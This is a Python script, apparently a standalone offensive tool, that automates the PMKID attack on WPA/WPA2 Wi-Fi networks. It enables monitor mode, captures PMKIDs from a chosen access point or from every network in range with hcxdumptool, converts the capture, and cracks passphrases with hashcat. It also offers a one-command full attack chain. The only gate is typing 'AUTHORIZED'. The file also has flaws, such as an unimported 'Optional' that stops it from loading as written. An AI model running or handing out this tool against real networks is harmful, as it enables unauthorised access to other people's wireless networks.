#!/usr/bin/env python3
"""
PMKID Attack Tool
Implements clientless WPA/WPA2 password recovery via PMKID attack
Based on hashcat/hcxtools methodology
AUTHORIZED USE ONLY - RESEARCH/TESTING IN CONTROLLED ENVIRONMENTS
"""

import os
import sys
import subprocess
import argparse
from datetime import datetime
from pathlib import Path
from colorama import Fore, Style, init
import time

init(autoreset=True)


class PMKIDAttack:
    """
    PMKID (Pairwise Master Key Identifier) Attack
    
    This attack exploits a vulnerability in the WPA/WPA2 4-way handshake
    that allows password recovery without capturing a full handshake or
    requiring clients to be connected.
    
    References:
    - https://hashcat.net/forum/thread-7717.html
    - CVE-2018-14526
    - https://www.evilsocket.net/2019/02/13/Pwning-WiFi-networks-with-bettercap-and-the-PMKID-clientless-attack/
    """
    
    def __init__(self, interface: str, output_dir: str = "captures"):
        self.interface = interface
        self.output_dir = output_dir
        self.monitor_interface = None
        os.makedirs(output_dir, exist_ok=True)
    
    def verify_authorization(self) -> bool:
        """Authorization check"""
        print(f"\n{Fore.RED}{'='*70}")
        print(f"{Fore.RED}PMKID ATTACK - AUTHORIZATION REQUIRED")
        print(f"{Fore.RED}{'='*70}\n")
        print(f"{Fore.YELLOW}This attack can compromise WPA/WPA2 networks without clients.")
        print(f"{Fore.YELLOW}Use ONLY in authorized environments.\n")
        print(f"{Fore.WHITE}Type 'AUTHORIZED' to proceed: {Fore.RESET}", end='')
        
        response = input().strip()
        if response != 'AUTHORIZED':
            print(f"\n{Fore.RED}[!] Authorization not confirmed.")
            return False
        
        print(f"\n{Fore.GREEN}[+] Proceeding with PMKID attack...")
        return True
    
    def check_dependencies(self) -> bool:
        """Check for required tools"""
        print(f"{Fore.YELLOW}[*] Checking dependencies...")
        
        required = {
            'hcxdumptool': 'git clone https://github.com/ZerBea/hcxdumptool && cd hcxdumptool && make && sudo make install',
            'hcxpcapngtool': 'git clone https://github.com/ZerBea/hcxtools && cd hcxtools && make && sudo make install',
            'hashcat': 'sudo apt install hashcat'
        }
        
        missing = []
        for tool, install_cmd in required.items():
            if not self._command_exists(tool):
                missing.append((tool, install_cmd))
        
        if missing:
            print(f"{Fore.RED}[!] Missing required tools:")
            for tool, cmd in missing:
                print(f"\n{Fore.YELLOW}  {tool}:")
                print(f"{Fore.WHITE}    {cmd}")
            return False
        
        print(f"{Fore.GREEN}[+] All dependencies available")
        return True
    
    def _command_exists(self, command: str) -> bool:
        """Check if command exists"""
        return subprocess.run(
            ['which', command],
            capture_output=True
        ).returncode == 0
    
    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode"""
        try:
            print(f"{Fore.YELLOW}[*] Enabling monitor mode on {self.interface}...")
            
            subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'down'], check=True)
            subprocess.run(['sudo', 'iw', self.interface, 'set', 'monitor', 'none'], check=True)
            subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'up'], check=True)
            
            self.monitor_interface = self.interface
            print(f"{Fore.GREEN}[+] Monitor mode enabled")
            return True
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error enabling monitor mode: {e}")
            return False
    
    def disable_monitor_mode(self):
        """Disable monitor mode"""
        if self.monitor_interface:
            print(f"{Fore.YELLOW}[*] Disabling monitor mode...")
            try:
                subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'down'])
                subprocess.run(['sudo', 'iw', self.interface, 'set', 'type', 'managed'])
                subprocess.run(['sudo', 'ip', 'link', 'set', self.interface, 'up'])
                print(f"{Fore.GREEN}[+] Monitor mode disabled")
            except:
                pass
    
    def capture_pmkid(
        self,
        bssid: str = None,
        channel: int = None,
        duration: int = 300
    ) -> Optional[str]:
        """
        Capture PMKID using hcxdumptool
        
        Args:
            bssid: Target BSSID (optional - will attack all if not specified)
            channel: Target channel (optional)
            duration: Capture duration in seconds
        
        Returns:
            Path to capture file
        """
        if not self.monitor_interface:
            print(f"{Fore.RED}[!] Monitor mode not enabled")
            return None
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        capture_file = f"{self.output_dir}/pmkid_{timestamp}.pcapng"
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}PMKID Capture")
        print(f"{Fore.CYAN}{'='*70}")
        if bssid:
            print(f"{Fore.WHITE}Target BSSID: {bssid}")
        else:
            print(f"{Fore.WHITE}Target: All networks (broadcast)")
        if channel:
            print(f"{Fore.WHITE}Channel: {channel}")
        print(f"{Fore.WHITE}Duration: {duration}s")
        print(f"{Fore.WHITE}Output: {capture_file}\n")
        
        # Build hcxdumptool command
        cmd = [
            'sudo', 'hcxdumptool',
            '-i', self.monitor_interface,
            '-o', capture_file,
            '--enable_status=1'
        ]
        
        if bssid:
            # Create filter file
            filter_file = f"{self.output_dir}/filter_{timestamp}.txt"
            with open(filter_file, 'w') as f:
                f.write(bssid.replace(':', '').upper() + '\n')
            cmd.extend(['--filterlist_ap', filter_file, '--filtermode=2'])
        
        if channel:
            cmd.extend(['-c', str(channel)])
        
        print(f"{Fore.YELLOW}[*] Starting PMKID capture...")
        print(f"{Fore.YELLOW}[*] This attack sends authentication requests to APs")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop\n")
        
        try:
            subprocess.run(cmd, timeout=duration)
        except subprocess.TimeoutExpired:
            print(f"\n{Fore.YELLOW}[*] Capture timeout reached")
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Capture stopped by user")
        
        if os.path.exists(capture_file) and os.path.getsize(capture_file) > 0:
            print(f"\n{Fore.GREEN}[+] Capture saved to {capture_file}")
            return capture_file
        else:
            print(f"\n{Fore.RED}[!] No data captured")
            return None
    
    def convert_for_hashcat(self, capture_file: str) -> Optional[str]:
        """
        Convert pcapng to hashcat format using hcxpcapngtool
        
        Args:
            capture_file: Path to pcapng capture file
        
        Returns:
            Path to hashcat format file
        """
        if not os.path.exists(capture_file):
            print(f"{Fore.RED}[!] Capture file not found: {capture_file}")
            return None
        
        hashcat_file = capture_file.replace('.pcapng', '.22000')
        
        print(f"\n{Fore.YELLOW}[*] Converting to hashcat format...")
        
        result = subprocess.run(
            [
                'hcxpcapngtool',
                '-o', hashcat_file,
                capture_file
            ],
            capture_output=True,
            text=True
        )
        
        print(result.stdout)
        
        if os.path.exists(hashcat_file):
            print(f"{Fore.GREEN}[+] Hashcat file created: {hashcat_file}")
            
            # Show statistics
            self._show_capture_stats(result.stdout)
            
            return hashcat_file
        else:
            print(f"{Fore.RED}[!] Conversion failed")
            return None
    
    def _show_capture_stats(self, output: str):
        """Parse and display capture statistics"""
        print(f"\n{Fore.CYAN}Capture Statistics:")
        
        stats = {
            'PMKID': 0,
            'EAPOL': 0,
            'Networks': 0
        }
        
        for line in output.split('\n'):
            if 'PMKID' in line:
                try:
                    stats['PMKID'] = int(line.split(':')[1].strip())
                except:
                    pass
            elif 'EAPOL' in line:
                try:
                    stats['EAPOL'] = int(line.split(':')[1].strip())
                except:
                    pass
        
        print(f"{Fore.WHITE}  PMKIDs captured: {stats['PMKID']}")
        print(f"{Fore.WHITE}  EAPOL messages: {stats['EAPOL']}\n")
        
        if stats['PMKID'] > 0:
            print(f"{Fore.GREEN}[✓] PMKID attack data available for cracking!")
        else:
            print(f"{Fore.YELLOW}[!] No PMKIDs captured - target may not be vulnerable")
    
    def crack_with_hashcat(
        self,
        hashcat_file: str,
        wordlist: str,
        attack_mode: int = 0,
        rules: str = None,
        mask: str = None
    ) -> bool:
        """
        Crack PMKID hashes using hashcat
        
        Args:
            hashcat_file: Path to hashcat format file (22000)
            wordlist: Path to wordlist
            attack_mode: 0=dictionary, 3=mask
            rules: Path to rules file (optional)
            mask: Mask for brute force (optional)
        
        Returns:
            True if cracked
        """
        if not os.path.exists(hashcat_file):
            print(f"{Fore.RED}[!] Hashcat file not found: {hashcat_file}")
            return False
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Hashcat PMKID Cracking")
        print(f"{Fore.CYAN}{'='*70}")
        print(f"{Fore.WHITE}Hash file: {hashcat_file}")
        print(f"{Fore.WHITE}Attack mode: {attack_mode}")
        if wordlist:
            print(f"{Fore.WHITE}Wordlist: {wordlist}")
        if mask:
            print(f"{Fore.WHITE}Mask: {mask}")
        if rules:
            print(f"{Fore.WHITE}Rules: {rules}\n")
        
        # Build hashcat command
        # Mode 22000 = WPA-PBKDF2-PMKID+EAPOL
        cmd = [
            'hashcat',
            '-m', '22000',  # WPA-PBKID-PMKID+EAPOL
            '-a', str(attack_mode),
            hashcat_file
        ]
        
        if attack_mode == 0:  # Dictionary
            if not wordlist:
                print(f"{Fore.RED}[!] Wordlist required for dictionary attack")
                return False
            cmd.append(wordlist)
            if rules:
                cmd.extend(['-r', rules])
        elif attack_mode == 3:  # Mask
            if not mask:
                print(f"{Fore.RED}[!] Mask required for mask attack")
                return False
            cmd.append(mask)
        
        # Add performance options
        cmd.extend([
            '-O',  # Optimized kernel
            '--force'  # Force even if OpenCL issues
        ])
        
        print(f"{Fore.YELLOW}[*] Starting hashcat...")
        print(f"{Fore.YELLOW}[*] This may take a long time depending on wordlist size\n")
        
        try:
            result = subprocess.run(cmd, capture_output=False, text=True)
            
            # Check if cracked
            potfile = os.path.expanduser('~/.hashcat/hashcat.potfile')
            if os.path.exists(potfile):
                print(f"\n{Fore.GREEN}[*] Checking for cracked passwords...")
                
                # Show results
                subprocess.run([
                    'hashcat',
                    '-m', '22000',
                    hashcat_file,
                    '--show'
                ])
                
                return True
            
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Cracking interrupted by user")
        except Exception as e:
            print(f"{Fore.RED}[!] Error during cracking: {e}")
        
        return False


def main():
    """Main execution"""
    parser = argparse.ArgumentParser(
        description='PMKID Attack Tool - Authorized Testing Only'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface'
    )
    parser.add_argument(
        '--action', '-a',
        choices=['capture', 'convert', 'crack', 'full'],
        required=True,
        help='Action to perform'
    )
    parser.add_argument(
        '--bssid', '-b',
        help='Target BSSID (optional)'
    )
    parser.add_argument(
        '--channel', '-c',
        type=int,
        help='Target channel (optional)'
    )
    parser.add_argument(
        '--duration', '-d',
        type=int,
        default=300,
        help='Capture duration in seconds'
    )
    parser.add_argument(
        '--capture-file',
        help='Capture file to convert/crack'
    )
    parser.add_argument(
        '--hashcat-file',
        help='Hashcat file to crack'
    )
    parser.add_argument(
        '--wordlist', '-w',
        help='Wordlist for cracking'
    )
    parser.add_argument(
        '--rules', '-r',
        help='Hashcat rules file'
    )
    parser.add_argument(
        '--mask', '-m',
        help='Hashcat mask (for mask attack)'
    )
    
    args = parser.parse_args()
    
    attack = PMKIDAttack(args.interface)
    
    # Verify authorization
    if not attack.verify_authorization():
        sys.exit(1)
    
    # Check dependencies
    if not attack.check_dependencies():
        print(f"\n{Fore.YELLOW}[*] Install missing tools and try again")
        sys.exit(1)
    
    # Execute action
    if args.action == 'capture':
        if attack.enable_monitor_mode():
            try:
                capture_file = attack.capture_pmkid(
                    args.bssid,
                    args.channel,
                    args.duration
                )
                if capture_file:
                    print(f"\n{Fore.GREEN}[+] Next step: Convert for hashcat")
                    print(f"{Fore.WHITE}    python pmkid_attack.py -i {args.interface} "
                          f"-a convert --capture-file {capture_file}")
            finally:
                attack.disable_monitor_mode()
    
    elif args.action == 'convert':
        if not args.capture_file:
            print(f"{Fore.RED}[!] --capture-file required")
            sys.exit(1)
        
        hashcat_file = attack.convert_for_hashcat(args.capture_file)
        if hashcat_file:
            print(f"\n{Fore.GREEN}[+] Next step: Crack with hashcat")
            print(f"{Fore.WHITE}    python pmkid_attack.py -i {args.interface} "
                  f"-a crack --hashcat-file {hashcat_file} -w wordlist.txt")
    
    elif args.action == 'crack':
        if not args.hashcat_file or not args.wordlist:
            print(f"{Fore.RED}[!] --hashcat-file and --wordlist required")
            sys.exit(1)
        
        attack.crack_with_hashcat(
            args.hashcat_file,
            args.wordlist,
            rules=args.rules,
            mask=args.mask
        )
    
    elif args.action == 'full':
        # Full attack chain
        if attack.enable_monitor_mode():
            try:
                # Capture
                capture_file = attack.capture_pmkid(
                    args.bssid,
                    args.channel,
                    args.duration
                )
                
                if capture_file:
                    # Convert
                    hashcat_file = attack.convert_for_hashcat(capture_file)
                    
                    if hashcat_file and args.wordlist:
                        # Crack
                        attack.crack_with_hashcat(
                            hashcat_file,
                            args.wordlist,
                            rules=args.rules
                        )
            finally:
                attack.disable_monitor_mode()


if __name__ == '__main__':
    main()
